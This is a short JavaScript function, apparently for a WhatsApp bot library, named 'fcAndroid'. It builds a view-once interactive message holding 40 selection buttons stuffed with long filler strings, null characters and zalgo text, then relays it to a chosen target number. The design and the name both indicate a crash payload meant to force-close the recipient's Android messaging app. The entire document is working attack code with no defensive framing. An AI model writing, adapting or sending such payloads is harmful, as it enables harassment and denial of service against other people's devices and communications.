async function fcAndroid(sock, target, customText) {
  const bigStr = "X".repeat(900);
  const nulls  = "\u0000".repeat(200);
  const zalgo  = "Z̸̢̛̗͚̮̝̘̽̓̈́͒̑͆͑͝a̶̡̢̛͔͚̺͎̳̲͓̓̈́͒̑͆͑͝l̴̡̢̛͔͚̺͎̳̲͓̓̈́͒̑͆͑͝g̴̡̢̛͔͚̺͎̳̲͓̓̈́͒̑͆͑͝ơ̴̡̢͔͚̺͎̳̲͓̓̈́͒̑͆͑͝".repeat(20);

  const buttons = [];
  for (let i = 0; i < 40; i++) {
    const params = JSON.stringify({
      title: bigStr + zalgo,
      sections: [{
        title: nulls,
        rows: [
          { id: "r1_" + i, title: bigStr + nulls, description: zalgo },
          { id: "r2_" + i, title: bigStr + zalgo,  description: nulls }
        ]
      }]
    });
    buttons.push({ name: "single_select", buttonParamsJson: params });
  }

  const payload = {
    viewOnceMessage: {
      message: {
        messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
        interactiveMessage: {
          body:   { text: "\u200B" },
          footer: { text: "\u200B" },
          header: { title: "\u200B", hasMediaAttachment: false },
          nativeFlowMessage: { buttons }
        }
      }
    }
  };

  const userJid = (sock.user && sock.user.id) ? sock.user.id : target;

  try {
    const msg = generateWAMessageFromContent(target, payload, { userJid });
    await sock.relayMessage(target, msg.message, { messageId: msg.key.id });
  } catch (e) {
    console.error('[FC-ANDROID]', e.message);
  }
}
